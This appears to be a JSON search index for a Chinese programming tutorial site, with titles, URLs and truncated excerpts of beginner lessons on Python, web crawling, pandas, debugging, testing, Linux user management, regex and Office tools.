  "k": " 第 2 课：变量与数据类型 上一课的程序是\"一次性\"的： 算完就没了。 这一课在整条路的哪里 第1课 环境与打印 第2课 变量与类型 ← 你在这里 第3课 条件与循环 一、为什么需要\"变量\" 假设你要算平均分： python print((85 + 92 + 78) / 3) 能算，但有问题 ：这个结果没被存下来，后面想再用一次，就得重算。 变量就是\"给数据起个名字，存起来\"。 python score1 = 85 score2 = 92 score3 = 78 average = (score1 + score2 + score3) / 3 print(average) 现在 average 这个名字里存着 85.0。 二、变量的规则 python age = 18 读作：\"把 18 存到 age 这个名字里\"。 规则 例子 等号右边算出来，存到左边 x = 1 + 2 → x 是 3 名字用字母、数字、下划线 user_name ✅ 不能以数字开头 1name ❌ 区分大小写 age 和 Age 是两个 不能用关键字 if 、 for 、 class ❌ ::: warn 名字起清楚 python a = 85 ❌ 一周后不知道 a 是什么 math_score = 85 ✅ 代码是写给人看的。 ::: 三、五种基本类型 ① 整数 int python age = 18 co"
 },
 {
  "t": "第 3 课：条件与循环",
  "s": "Python 课程 · if/elif/else、for、while、break",
  "u": "pages/py03-flow.html",
  "k": " 第 3 课：条件与循环 到目前为止，程序只会 从上往下一行行执行 。 这一课在整条路的哪里 第2课 变量与类型 第3课 条件与循环 ← 你在这里 第4课 函数 这一课之后，程序才会有\"判断\"和\"重复\"。 一、为什么需要判断 原始程序： python score = 75 print(\"及格\") 不管 75 还是 15，都打印\"及格\"。 现实里要\"看情况\"： 如果 分数 = 60，输出及格 否则，输出不及格 二、if 的基本写法 python score = 75 if score = 60: print(\"及格\") 三个要素 ： if 条件: 要做的事（前面缩进 4 个空格） ::: danger 冒号和缩进 python if score = 60 ❌ 少了冒号 print(\"及格\") if score = 60: print(\"及格\") ❌ 没有缩进 冒号 + 缩进，是 Python 的语法，不是建议。 ::: 三、if / elif / else python score = 75 if score = 90: print(\"优秀\") elif score = 60: print(\"及格\") else: print(\"不及格\") 执行逻辑 ： 从上往下判断，命中一个就跳过剩下的 全都不中 → 执行 else 关键字 意思 if 如果 elif 否则如果（可以有很多个） el"
 },
 {
  "t": "第 4 课：函数",
  "s": "Python 课程 · 参数、返回值、作用域、lambda",
  "u": "pages/py04-function.html",
  "k": " 第 4 课：函数 现在你会写的代码， 开始重复了。 这一课在整条路的哪里 第3课 条件与循环 第4课 函数 ← 你在这里 第5课 列表与字典 一、为什么需要函数 假设你要算三次平均分： python a = (85 + 92 + 78) / 3 b = (90 + 88 + 95) / 3 c = (60 + 70 + 80) / 3 三次都写了同样的公式。 如果规则变了（比如要去掉最高分再平均），三处都要改。 函数就是：把一段代码打包，起个名字，随时调用。 python def average(a, b, c): return (a + b + c) / 3 print(average(85, 92, 78)) print(average(90, 88, 95)) 二、定义与调用 python def 函数名(参数): 要做的事 return 结果 python def greet(): print(\"你好\") greet() 调用，输出\"你好\" def 是\"定义\"，调用时写 名字() 。 ::: warn 定义了不等于执行 python def greet(): print(\"你好\") 到这里，屏幕上什么都没有！ greet() 这一行才真正执行 ::: 三、参数：给函数\"输入\" python def greet(name): print(f\"你好，{name}\") gree"
 },
 {
  "t": "第 5 课：列表与字典",
  "s": "Python 课程 · 增删改查、遍历、推导式",
  "u": "pages/py05-container.html",
  "k": " 第 5 课：列表与字典 到现在为止，一个变量只能存 一个值 。 这一课在整条路的哪里 第4课 函数 第5课 列表与字典 ← 你在这里 第6课 文件与异常 这一课之后，你就能\"一次处理一批数据\"了。 一、为什么需要列表 存 5 个学生的分数： python s1 = 85 s2 = 92 s3 = 78 s4 = 60 s5 = 95 要存 500 个呢？ python scores = [85, 92, 78, 60, 95] 一个变量，装一串数据。 二、列表的基本操作 python scores = [85, 92, 78] scores[0] 85 （从 0 开始！） scores[ 1] 78 最后一个 len(scores) 3 长度 scores[0:2] [85, 92] 切片（不含结尾） ::: warn 索引从 0 开始 [85, 92, 78] 里： 索引 0 → 85 索引 1 → 92 索引 2 → 78 取 scores[3] 会 IndexError。 ::: 增删改 python scores = [85, 92] scores.append(78) 末尾加 → [85, 92, 78] scores.insert(0, 100) 插到开头 → [100, 85, 92, 78] scores[0] = 99 改 → [99, 85, 92, 78] "
 },
 {
  "t": "第 6 课：文件与异常",
  "s": "Python 课程 · 读写、pathlib、try/except",
  "u": "pages/py06-file.html",
  "k": " 第 6 课：文件与异常 程序关掉， 变量里的数据就没了。 这一课在整条路的哪里 第5课 列表与字典 第6课 文件与异常 ← 你在这里 第7课 类与对象 一、为什么需要文件 python scores = [85, 92, 78] 关掉程序，这个列表就消失了 要\"下次还能看到\"，就得写到文件里。 二、读文件 python with open(\"data.txt\", \"r\", encoding=\"utf 8\") as f: content = f.read() print(content) 拆开看 ： 部分 意思 open(...) 打开文件 \"r\" 读模式 encoding=\"utf 8\" 用 UTF 8 编码（中文必须） as f 给文件对象起名 f with 用完自动关闭 ::: warn 一定要写 encoding 不写的话，Windows 默认用 GBK，中文会乱码。 养成习惯：所有文本文件都写 encoding=\"utf 8\" 。 ::: 三种读法 python 1. 全部读成一个字符串 content = f.read() 2. 读成列表，每行一个元素 lines = f.readlines() 3. 逐行读（大文件推荐） for line in f: print(line.strip()) 文件很大时用第 3 种 ，不会一次占满内存。 三、写文件 python wit"
 },
 {
  "t": "第 7 课：类与对象",
  "s": "Python 课程 · self、__init__、继承、组合",
  "u": "pages/py07-oop.html",
  "k": " 第 7 课：类与对象 函数把\"动作\"打包了， 类把\"数据 + 动作\"一起打包。 这一课在整条路的哪里 第6课 文件与异常 第7课 类与对象 ← 你在这里 第8课 模块与包 这一课是 Python 基础里最\"抽象\"的，慢一点没关系。 一、先看问题 管理一个学生的信息，用字典： python student = {\"name\": \"张三\", \"scores\": [85, 92]} def average(s): return sum(s[\"scores\"]) / len(s[\"scores\"]) print(average(student)) 问题 ：数据和操作是分开的。别人拿到 student 不知道应该调哪个函数。 类就是：把\"数据\"和\"操作这些数据的函数\"绑在一起。 二、定义类 python class Student: def __init__(self, name, scores): self.name = name self.scores = scores def average(self): return sum(self.scores) / len(self.scores) 用： python s = Student(\"张三\", [85, 92]) print(s.name) 张三 print(s.average()) 88.5 Student 是类（模板）， s 是"
 },
 {
  "t": "第 8 课：模块、包与第三方库",
  "s": "Python 课程 · import、pip、venv、requirements",
  "u": "pages/py08-module.html",
  "k": " 第 8 课：模块、包与第三方库 你的代码开始变长了， 一个文件装不下。 这一课在整条路的哪里 第6课 文件与异常 第7课 类与对象 第8课 模块与包 ← 你在这里 第9课 实战项目 一、为什么要把代码拆开 假设你的项目长到 800 行： python main.py def 登录(): ... def 记账(): ... def 统计(): ... def 存文件(): ... ... 问题 ： 问题 后果 太长 找一段代码要翻很久 功能混在一起 改一处可能影响别处 没法复用 换个项目要复制粘贴 多人协作 都改同一个文件，冲突不断 拆成多个文件，就是\"模块化\"。 二、模块是什么 一个 .py 文件，就是一个模块。 项目/ ├── main.py ├── math_tools.py ← 一个模块 └── file_tools.py ← 另一个模块 math_tools.py ： python def average(nums): return sum(nums) / len(nums) PI = 3.14159 main.py 里怎么用？ 三、import 的四种写法 ① 导入整个模块 python import math_tools print(math_tools.average([1, 2, 3])) print(math_tools.PI) 调用时要带模块名前缀。 ② 导入"
 },
 {
  "t": "第 9 课：实战记账工具",
  "s": "Python 课程 · 把九课拼成一个能用的程序",
  "u": "pages/py09-project.html",
  "k": " 第 9 课：实战——命令行记账工具 把前八课全部用上， 做一个你自己会用的东西。 这一课在整条路的哪里 第7课 类与对象 第8课 模块与包 第9课 实战项目 ← 终点 这一课不再教新语法，只教\"怎么把学过的东西拼起来\"。 一、先想清楚要做什么 需求 （用大白话写）： 1. 我能记一笔账：花在什么上、多少钱、什么时候 2. 我能看到所有记录 3. 我能按分类看总共花了多少 4. 关掉程序再打开，记录还在 5. 我能删掉记错的 ::: tip 先写需求，再写代码 新手常犯的错：一上来就打开编辑器敲代码。 先把\"要做什么\"写成 5 条，后面每一行代码都有依据。 ::: 二、设计：数据结构 一条记录需要什么？ 字段 例子 类别 吃饭 金额 25.5 备注 午饭 时间 2026 12 05 用字典表示一条记录： python {\"category\": \"吃饭\", \"amount\": 25.5, \"note\": \"午饭\", \"time\": \"2026 12 05\"} 整个账本 = 字典的列表： python records = [ {...}, {...} ] 存文件用 JSON （第 6 课学过）。 三、设计：函数怎么分 功能 函数 读账本 load() 存账本 save(records) 加一笔 add(records, category, amount, note) 列出来 show("
 },
 {
  "t": "AI 怎么帮你写代码",
  "s": "编程世界 · 好问法、局限、把它当老师",
  "u": "pages/40-ai.html",
  "k": " AI 怎么帮你写代码 你现在就在用。 但\"会用\"和\"用得好\"，差得很远。 它能做什么 场景 效果 解释报错 ★★★★★ 解释概念 ★★★★★ 写样板代码 ★★★★☆ 重构、优化 ★★★★☆ 从零设计架构 ★★★☆☆ 保证代码正确 ★★☆☆☆ 三个必须知道的局限 ① 会编造 它会一本正经地给你不存在的函数、不存在的 API。这叫 幻觉 。 ::: warn 判断方法 代码看不懂就别用。 让它解释每一行，解释不通的，多半是编的。 ::: ② 知识有截止时间 新版本的库、新语法，它可能不知道。 ③ 不理解你的真实需求 你说「做个登录」，它给你一个完整登录——但你真正要的是「和学校统一认证对接」。 它不知道你没说出口的东西。 怎么问才有效 差的问法 帮我写个网页 好的问法 我在做一个学生成绩查询页面： 技术：Vue 3 + 组合式 API 需要：输入学号 → 调用接口 → 显示成绩表 约束：没有后端，先用假数据 输出：完整代码 + 每步注释 要素：背景 + 技术栈 + 输入输出 + 约束。 四个必用句式 句式 用途 「 解释这段代码 」 看不懂就让它讲 「 为什么不这样写 」 理解设计取舍 「 还有什么做法 」 打开思路 「 这行如果删掉会怎样 」 检验是否真的理解 拿它当老师，而不是代笔 ::: tip 一个分界线 它写、你抄 → 你什么都没学到。 你写、它挑错 → 你在进步。 让它出"
 },
 {
  "t": "Python 基础语法",
  "s": "编程世界 · 列表字典、推导式、虚拟环境",
  "u": "pages/155-python-basic.html",
  "k": " Python 语法速查 这一篇是 查语法用的 ，不是用来入门的。 ::: tip 想系统学 Python 从零开始请走课程： [Python 学习路线](py00 track.html) （八课，从装环境到会写类）。 本篇适合\"已经会写，忘了某个语法\"时来翻。 ::: ::: tip 前置知识 先看 [编程语言地图](38 languages.html)。 ::: 一、变量与类型 python name = \"张三\" str age = 18 int score = 92.5 float ok = True bool nothing = None NoneType print(type(age)) <class 'int' Python 是动态类型 ：变量不声明类型，值有类型。 二、字符串 python s = \"Hello\" s.upper() 大写 s.lower() 小写 s.strip() 去首尾空白 s.replace(\"l\", \"L\") 替换 s.split(\",\") 分割成列表 \" \".join([\"a\",\"b\"]) 拼接 len(s) 长度 f string（最常用） name = \"张三\" f\"你好，{name}，明年 {18+1} 岁\" ::: tip 用 f string，别用 + 拼接 python \"你好，\" + name 容易漏空格 f\"你好，{nam"
 },
 {
  "t": "Python 文件与异常",
  "s": "编程世界 · 读写、路径、CSV/JSON",
  "u": "pages/156-python-file.html",
  "k": " Python 文件与异常 ::: tip 这一篇是速查 想系统学，走课程： [Python 第 6 课：文件与异常](py06 file.html) 。 本篇适合「已经会写、忘了某个细节」时来翻。 ::: 读写文件、处理错误， 实际项目天天用。 ::: tip 前置知识 先看 [Python 基础语法](155 python basic.html)。 ::: 一、读文件 python 推荐：with 会自动关闭 with open(\"data.txt\", \"r\", encoding=\"utf 8\") as f: content = f.read() 全部读成一个字符串 with open(\"data.txt\", \"r\", encoding=\"utf 8\") as f: lines = f.readlines() 读成列表，每行一个元素 with open(\"data.txt\", \"r\", encoding=\"utf 8\") as f: for line in f: 逐行（大文件推荐） print(line.strip()) ::: warn 一定要指定 encoding 不写的话，Windows 默认 GBK，中文会乱码。 统一写 encoding=\"utf 8\" 。 ::: 二、写文件 python with open(\"out.txt\", \"w\", encoding=\"utf"
 },
 {
  "t": "爬虫入门",
  "s": "编程世界 · requests、解析、分页、合规",
  "u": "pages/157-python-crawler.html",
  "k": " 爬虫入门 自动把网页上的信息收集下来。 先学规则，再学技术。 ::: tip 前置知识 先看 [Python 基础语法](155 python basic.html)、[一次网页访问的完整过程](31 http.html)。 ::: 一、先看 robots.txt https://网站.com/robots.txt 它写明哪些路径不允许爬。 ::: danger 爬虫的三条底线 ① 遵守 robots.txt ② 别高频请求（加延时，别把人家服务器打挂） ③ 别爬个人隐私、付费内容、明确禁止的数据 ::: 二、最简单的：requests bash pip install requests python import requests r = requests.get(\"https://example.com\", timeout=10) print(r.status_code) 200 print(r.text[:200]) 前 200 个字符 带请求头（伪装成浏览器） python headers = { \"User Agent\": \"Mozilla/5.0 (Windows NT 10.0; Win64; x64) \" \"AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36\" } r = reques"
 },
 {
  "t": "数据处理 pandas",
  "s": "编程世界 · 筛选、分组、合并、导出",
  "u": "pages/158-python-data.html",
  "k": " 数据处理：pandas 几千行 Excel， 用 Python 处理比手点快一百倍。 一、先搞清 pandas 是什么 它是\" 能装进内存的表格 + 能编程操作 \"。 Excel pandas 工作簿 DataFrame 一行 Series （一行或一列） 筛选 df[条件] 透视表 groupby VLOOKUP merge 会 Excel，就理解了一半。 二、装 bash pip install pandas openpyxl 三、读数据 python import pandas as pd df = pd.read_excel(\"成绩.xlsx\") df = pd.read_csv(\"data.csv\", encoding=\"utf 8\") df = pd.read_csv(\"data.csv\", encoding=\"gbk\") 中文 CSV ::: warn encoding 一定要试 Windows 导出的 CSV 常是 GBK。 报 UnicodeDecodeError 就换编码试。 ::: 四、先\"看\"再\"改\" python df.head() 前 5 行 df.tail(3) 后 3 行 df.shape (行数, 列数) df.columns 列名 df.dtypes 每列类型 df.info() 概况 + 缺失情况 df.describe() 数值列的统计（均"
 },
 {
  "t": "调试与排错思维",
  "s": "编程世界 · 分层定位、二分法、复盘",
  "u": "pages/80-debug.html",
  "k": " 调试与排错思维 高手和新人最大的差距， 就在这一步。 一、排错的基本顺序 1. 复现：能稳定重现吗 2. 定位：哪一层出的问题 3. 缩小：二分法砍掉一半可能 4. 验证：改完真的好了吗 5. 复盘：为什么会发生 ::: warn 最忌讳的 \"我感觉是这里的问题\" → 直接改 → 更乱了。 先证明，再动手。 ::: 二、分层定位 一个网页出问题，先判断是哪一层： 浏览器（前端） ↓ 网络（请求） ↓ 服务器（nginx / 后端） ↓ 数据库 方法：在每一层留个\"检查点\"。 层 检查手段 前端 F12 Console / Network 网络 curl / ping 后端 日志 / 断点 数据库 直接执行 SQL 三、二分法 范围太大时，砍一半。 问题在 100 个文件里？ → 先在 50 那里检查 → 不在？那就是另外 50 → 继续砍 七次就能从 100 个里定位到 1 个。 四、读报错的三步 1. 看最后一行（真正的错误） 2. 找关键词（error / failed / denied / not found） 3. 看文件路径和行号 ::: tip 别只看第一行 第一行往往是\"外层包装\"，最后一行才是根因。 ::: 五、五个万能招数 招数 说明 console.log / print 最简单，看变量到底是多少 断点 停下来看状态 注释法 注释掉一半代码，看还错不错 最小复"
 },
 {
  "t": "代码规范与可读性",
  "s": "编程世界 · 命名、函数、注释、格式化",
  "u": "pages/81-code-style.html",
  "k": " 代码规范与可读性 代码是写给人看的， 顺便让机器执行。 一、为什么规范值得认真对待 先说一个场景： 三个月后你打开自己写的文件，看到： js const d = new Date() let x = arr.filter(i = i.s === 1).map(i = i.n) if (x.length 0) { ... } d 、 x 、 i.s 、 i.n —— 你要花三分钟才能想起来这是\"筛选已完成的项并取出名字\"。 这就是\"可读性成本\"。它不体现为 bug，但每天都在消耗你。 二、命名：第一个也是最有效的规则 类型 规则 例子 变量/函数 小驼峰 userName getUserById 类/组件 大驼峰 UserCard 常量 全大写 MAX_RETRY 布尔值 加 is/has/can isLoading hasPermission 事件处理 handle + 事件 handleSubmit 文件 短横线或小驼峰 user card.vue ::: warn 三条禁止 1. 拼音 ： dqcl 、 xs 谁也看不懂 2. 单字母 （除循环变量）： a 、 b 、 x 3. 缩写 ： usr 、 msg 、 btn ——省两个字母，换来每次都要辨认 ::: 判断标准：名字念出来，别人能听懂是什么。 三、函数：短，且只做一件事 js // ❌ 一个函数干五件事 functi"
 },
 {
  "t": "设计模式入门",
  "s": "编程世界 · 单例、工厂、观察者、策略",
  "u": "pages/82-patterns.html",
  "k": " 设计模式入门 不是要背 23 种， 是遇到\"这个场景好像见过\"时，有名字可叫。 一、先放下\"必须学\"的执念 设计模式是 前人踩坑总结的名字 ，不是技术门槛。 新手背 23 种模式，大概率是浪费时间——因为你没有对应的场景，背了也记不住，记住了也想不到用。 正确顺序：先写代码 → 觉得别扭 → 发现\"这里老是复制粘贴\" → 才知道需要模式。 二、单例：全局只有一个 场景 ：数据库连接池、全局配置、日志器——多份实例会出问题。 js let instance = null function getConfig() { if (!instance) { instance = { apiUrl: '...', debug: false } } return instance } 前端的 axios 实例、Pinia 的 store，本质都是单例。 三、工厂：把\"创建\"集中起来 场景 ：根据类型创建不同对象，创建逻辑复杂。 js function createButton(type) { if (type === 'primary') return new PrimaryButton() if (type === 'danger') return new DangerButton() return new Button() } 好处 ：以后加一种按钮，只改这一处。 四、观察者：一个变了，通"
 },
 {
  "t": "测试入门",
  "s": "编程世界 · 单元测试、边界条件、E2E",
  "u": "pages/83-testing.html",
  "k": " 测试入门 改一处代码，怎么知道没弄坏别处？ 靠测试，不靠勇气。 一、先说清楚测试到底在测什么 很多人以为测试是\"证明代码是对的\"。 其实测试是\"证明某个行为在某种输入下等于某个结果\"。 js expect(add(1, 2)).toBe(3) 这句话只保证：给定 1 和 2，会得到 3。 它不保证 add 函数完美。 二、测试金字塔 E2E（端到端） 少，慢，最真实 ───────────── 集成测试 中 ─────────────────── 单元测试 多，快，最便宜 层级 测什么 速度 数量 单元 一个函数 毫秒 最多 集成 几个模块配合 秒 中等 E2E 真点页面 十几秒 最少 投入产出比最高的是单元测试。 三、一个测试的结构 三句话：准备 → 执行 → 断言 js test('及格判断：59 分不及格', () = { // 准备 const score = 59 // 执行 const result = isPass(score) // 断言 expect(result).toBe(false) }) ::: tip 测试名要写\"行为\" ❌ test('测试 isPass') ✅ test('59 分判定为不及格') 失败时，光看名字就知道哪里坏了。 ::: 四、跑起来 bash npm install D vitest npx vitest package.json"
 },
 {
  "t": "版本与发布",
  "s": "编程世界 · 语义化版本、CHANGELOG、回滚",
  "u": "pages/84-release.html",
  "k": " 版本与发布 别人问你\"这个项目什么版本\"， 你需要有答案。 一、版本号不是随便编的 1.4.2 ↑ ↑ ↑ │ │ └── 修订号：修 bug，不改功能 │ └──── 次版本：加功能，向后兼容 └────── 主版本：不兼容的改动 这套叫语义化版本（SemVer），全世界通用。 你的改动 版本怎么变 修了一个错别字 1.4.2 → 1.4.3 加了一个导出按钮 1.4.2 → 1.5.0 改了接口参数结构 1.5.0 → 2.0.0 ::: tip 为什么这个规则重要 用 npm 装包时写的 ^1.4.0 ，意思是\"1.x 里最新的\"。 如果你不按规则发版，别人的项目会莫名其妙挂掉。 ::: 二、CHANGELOG：写给\"未来的你\" markdown [1.5.0] 2026 12 05 新增 支持深色模式 搜索框记忆历史记录 修复 修复移动端菜单点不开 修复导出文件名乱码 变更 默认端口从 3000 改为 8080 为什么要写 ： 用户知道升级有什么变化 出问题了能快速定位\"哪个版本引入的\" 你自己半年后能想起来 三、提交信息：CHANGELOG 的原料 <类型 : <说明 feat 新功能 fix 修 bug docs 文档 style 格式 refactor 重构 test 测试 chore 杂项 feat(search): 增加搜索历史 fix(login): 修复回车"
 },
 {
  "t": "Linux 用户与组",
  "s": "编程世界 · 用户、组、权限、安全习惯",
  "u": "pages/85-linux-users.html",
  "k": " Linux 用户与组 sudo 、 、 permission denied —— 根都在这。 ::: tip 前置知识 先看 [权限与 root](08 permission.html)。 ::: 一、三个文件 文件 存什么 /etc/passwd 用户信息（谁能登录） /etc/shadow 密码哈希（只有 root 能读） /etc/group 组信息 二、看用户 bash whoami 我是谁 id 我的 UID、GID、所属组 cat /etc/passwd 所有用户 getent passwd 同上（更规范） /etc/passwd 一行： cs549:x:1000:1000:,,,:/home/cs549:/bin/bash ↑ ↑ ↑ ↑ ↑ ↑ ↑ 用户 密码 UID GID 备注 家目录 登录 shell UID 1000 通常是第一个普通用户，0 是 root。 三、创建用户 bash sudo useradd m s /bin/bash 用户名 创建 + 家目录 sudo passwd 用户名 设密码 sudo usermod aG sudo 用户名 加入 sudo 组 ::: warn a 不能省 usermod G sudo 用户 会 覆盖 原有组。 usermod aG 才是 追加 。 ::: 四、组 bash groups 我属于哪些组 getent"
 },
 {
  "t": "软件工程基础",
  "s": "编程世界 · 需求、模型、文档、上线",
  "u": "pages/171-software-eng.html",
  "k": " 软件工程基础 写代码只是其中一环， 把项目做成才是工程。 ::: tip 前置知识 先看 [Git 入门](25 git.html)、[测试入门](83 testing.html)。 ::: 一、软件生命周期 需求 → 设计 → 开发 → 测试 → 上线 → 维护 大部分时间花在\"维护\"，不是\"开发\"。 二、三种开发模型 模型 特点 适合 瀑布 一步步来，不能回头 需求极稳定的项目 敏捷 小步快跑，持续交付 大多数项目 迭代 先做核心，再完善 需求不明确 现在主流是敏捷 ：两周一个迭代，每周可交付。 三、需求怎么提 用户故事格式 ： 作为 <角色 ，我想 <做什么 ，以便 <达到什么目的 例： 作为学生，我想按学号查成绩，以便快速确认自己是否及格。 ::: warn 别把\"方案\"当\"需求\" ❌ \"加一个下拉框\" ✅ \"用户需要按班级筛选\" 方案可能过时，需求不会。 ::: 四、设计要看什么 层 内容 架构 前后端分离？单体还是微服务？ 模块 拆成哪几块 数据 表结构、接口格式 部署 单机？多台？云？ 小项目不用写厚文档，画个图就够。 五、开发规范 □ 分支怎么用 □ 提交信息怎么写 □ 代码风格（用格式化工具） □ 评审流程 □ 谁能合并主干 六、测试分层 类型 谁做 单元测试 开发 集成测试 开发 系统测试 测试 验收测试 用户/产品 七、上线 灰度发布：先给 5% 用户 蓝绿"
 },
 {
  "t": "分布式系统入门",
  "s": "编程世界 · CAP、负载均衡、消息队列",
  "u": "pages/172-distributed.html",
  "k": " 分布式系统入门 一台机器扛不住， 就多来几台。 ::: tip 前置知识 先看 [HTTP API 设计](75 api.html)、[Redis 与缓存](78 redis.html)。 ::: 一、为什么要分布式 原因 说明 性能 一台不够快 容量 数据装不下 可用性 一台挂了还有别的 地理 用户遍布各地 二、分布式带来的新问题 ① 网络不可靠（会丢、会慢、会断） ② 时钟不同步（无法确定先后） ③ 部分失败（一半成功一半失败） ④ 一致性（多份数据怎么保持一致） 单机时不存在的问题，全都冒出来了。 三、CAP 定理 一致性（C）、可用性（A）、分区容错（P）三者不可兼得。 网络分区一定会发生（P 必须有） 所以只能在 C 和 A 之间选： CP：保证一致，可能拒绝服务（如银行） AP：保证可用，可能读到旧数据（如社交） ::: tip 实际中 大多数系统选 AP ，用\"最终一致\"来补救。 \"最终一致\" = 短暂不一致，但很快会一致。 ::: 四、一致性模型 模型 说明 强一致 写完立刻能读到 最终一致 过一会儿能读到 因果一致 有因果关系的保证顺序 五、负载均衡 用户 → 负载均衡器 → 多台服务器 策略 说明 轮询 一个个来 加权 性能好的多分 最少连接 谁闲给谁 IP 哈希 同一用户固定一台 六、缓存 请求 → 缓存命中？→ 返回 ↓ 没有 查数据库 → 写回缓存 问题"
 },
 {
  "t": "正则表达式",
  "s": "编程世界 · 常用模式、分组、调试",
  "u": "pages/187-regex.html",
  "k": " 正则表达式 查找和替换的终极工具。 学一次，用一辈子。 一、它到底解决什么问题 需求：从一段文本里找出所有手机号。 不用正则 ：遍历字符、判断长度、检查首位是不是 1……几十行。 用正则 ： 1[3 9]\\d{9} ——一个表达式。 正则的本质是\"描述文本的规律\"。 二、五个基础符号 符号 含义 例子 . 任意字符 a.c 匹配 abc、a1c \\d 数字 \\d\\d 匹配 12 \\w 字母数字下划线 \\w+ 匹配 hello_1 \\s 空白 \\s+ 匹配多个空格 [] 字符集 [abc] 匹配 a 或 b 或 c 三、量词：重复几次 符号 含义 0 次或多次 + 1 次或多次 ? 0 或 1 次 {n} 正好 n 次 {n,m} n 到 m 次 \\d+ 是最常用的组合：一个或多个数字。 四、位置与分组 ^ 开头 $ 结尾 () 分组，可以单独提取 或 例子： regex ^\\d{3} \\d{4}$ 只能是 \"123 4567\" (\\d{4}) (\\d{2}) 提取年月 cat dog 猫或狗 五、四个实用模式（直接抄） regex 手机号 ^1[3 9]\\d{9}$ 邮箱 ^[\\w. ]+@[\\w ]+\\.[a zA Z]{2,}$ 身份证 ^\\d{17}[\\dXx]$ 中文 [\\u4e00 \\u9fa5]+ ::: warn 别用正则验证一切 邮箱的\"完美正则\"长得吓人，而且仍"
 },
 {
  "t": "Office 实用技巧",
  "s": "办公与英语 · Word 样式、Excel 函数、PPT 设计",
  "u": "pages/49-office.html",
  "k": " Office 实用技巧 课程要交文档，工作要写报告。 这些技巧能省大量时间。 ![样式对了，全篇都变](../assets/img/office.svg) 一、Word 三个最该会的 技巧 做法 样式 用\"标题 1/2/3\"而不是手动调字号 自动目录 引用 → 目录（样式用对了才能生成） 分节符 页面布局 → 分隔符 → 分节符（换页 + 独立页眉） ::: tip 为什么要用样式 手动调字号的话，改一次格式要全篇翻。 用样式，改一次\"标题 1\"全篇跟着变 ，还能自动生成目录。 ::: 常用快捷键 按键 作用 Ctrl + Enter 分页 Ctrl + Shift + C/V 复制/粘贴格式 Ctrl + Z 撤销（可以连按 20 次） F4 重复上一步操作 Ctrl + Shift + 8 显示/隐藏段落标记 论文/作业格式 标题：黑体 三号 居中 正文：宋体 小四 1.5 倍行距 页边距：上下 2.54cm，左右 3.17cm（默认） 先设好样式再写内容 ，比写完再调快十倍。 常见坑 现象 原因 页码突然从 1 重新开始 有分节符，且没设\"续前节\" 目录更新后页码错 没按 F9 更新整个目录 图片到处跑 环绕方式设成\"嵌入型\" 文档突然很大 图片没压缩 二、Excel 必会的四件事 excel =SUM(A1:A10) 求和 =AVERAGE(B1:B10) 平均 =IF("
 },
 {
  "t": "Excel 进阶",
  "s": "办公与英语 · VLOOKUP、透视表、条件格式",
  "u": "pages/60-excel.html",
  "k": " Excel 进阶 会用这几个函数， 绝大多数表格活都能干。 ::: tip 前置知识 先看 [Office 实用技巧](49 office.html) 里的 Excel 部分。 ::: 一、五个必会函数 ① IF 条件判断 excel =IF(A1 =60,\"及格\",\"不及格\") ② SUMIF 条件求和 excel =SUMIF(部门列,\"销售部\",金额列) ③ COUNTIF 条件计数 excel =COUNTIF(成绩列,\" =90\") ④ VLOOKUP 查表 excel =VLOOKUP(查找值, 查找区域, 返回第几列, 0) 第 4 个参数写 0 表示精确匹配 （99% 的情况）。 ⑤ IFERROR 兜底 excel =IFERROR(VLOOKUP(...), \"未找到\") 避免满屏 N/A 。 二、VLOOKUP 为什么总失败 现象 原因 全是 N/A 查找值两边格式不一致（一个文本一个数字） 返回错的行 第 4 个参数忘了写 0 返回 REF! 查找区域没锁（下拉时跑偏了） ::: tip 三个排查动作 1. 用 =A1=B1 看两边是否相等 2. 用 LEN() 看有没有隐藏空格 3. 查找区域记得加 $ ： $A$1:$C$100 ::: 三、数据透视表（神器） 一拖一拉就出统计表。 插入 → 数据透视表 → 选数据区域 行：部门 列：月份 值：金额（求"
 },
 {
  "t": "Word 长文档排版",
  "s": "办公与英语 · 样式、目录、分节符",
  "u": "pages/61-word.html",
  "k": " Word 长文档排版 写论文、写报告、写手册—— 排版靠样式，不靠手调。 ::: tip 前置知识 先看 [Office 实用技巧](49 office.html) 的 Word 部分。 ::: 一、核心思路：一切靠样式 标题 1 → 章 标题 2 → 节 标题 3 → 小节 正文 → 段落 写的时候只选样式，不调字号。 最后统一改样式，全篇跟着变。 二、设置样式（一次配好） 开始 → 样式 → 右键\"标题 1\"→ 修改 层级 常用格式 标题 1 黑体 三号 加粗 居中 标题 2 黑体 四号 加粗 标题 3 宋体 小四 加粗 正文 宋体 小四 1.5 倍行距 首行缩进 2 字符 ::: tip 首行缩进别用空格 右键段落 → 特殊格式 → 首行缩进 2 字符。 用空格会因为字体变化错位。 ::: 三、自动目录 前提：标题用了样式。 引用 → 目录 → 自动目录 更新： 右键目录 → 更新域 → 更新整个目录 （或按 F9 ）。 ::: warn 目录页码不对 多半是没更新。改了内容后 一定要更新域 。 ::: 四、页眉页脚与分节 需求 ：封面不要页码，正文从 1 开始。 1. 光标放在要分页的位置 2. 页面布局 → 分隔符 → 分节符（下一页） 3. 双击正文页的页脚 → 取消\"链接到前一节\" 4. 插入页码 → 设置起始页码为 1 关键 ： 分节符 ≠ 分页符 。 符号 作用"
 },
 {
  "t": "PPT 设计与演讲",
  "s": "办公与英语 · 排版原则、演讲技巧",
  "u": "pages/62-ppt.html",
  "k": " PPT 设计与演讲 做PPT不是\"把字打上去\"，是 帮人听懂一件事 。 一、三个原则 原则 说明 一页一观点 一页只讲一件事 字少图多 观众是看，不是读 大字号 正文 ≥ 24pt，标题 ≥ 32pt ::: warn 最常见的错误 一页写满 300 字，然后照着念。 观众会自己读，然后不听你说。 ::: 二、结构模板 页 内容 封面 标题 + 副标题 + 姓名/日期 目录 3~5 个部分 背景/问题 为什么要讲这个 主体 每个部分 2~4 页 总结 三句话回顾 致谢 Q&A 三、排版技巧 技巧 做法 对齐 选中多个对象 → 格式 → 对齐 统一字体 开始 → 替换 → 替换字体 用母版 视图 → 幻灯片母版（改一次全篇生效） 留白 四周留 10% 边距 配色 主色 + 强调色，最多三种 ::: tip 字体选择 中文：思源黑体 / 微软雅黑 英文：Arial / Roboto 别用宋体做大标题，显得像Word截图。 ::: 四、演讲技巧 问题 解法 紧张 提前讲三遍，第一句背熟 语速快 每句说完停一秒 忘词 每页只写关键词，不写全文 超时 删掉 20% 内容，留缓冲 ::: tip 眼神看哪 不要看屏幕，看 最后排的人 。 他们会给你反馈，而且看起来自信。 ::: 五、常见坑 现象 原因 放映时字体变了 对方电脑没这个字体，打包时嵌入字体 图片模糊 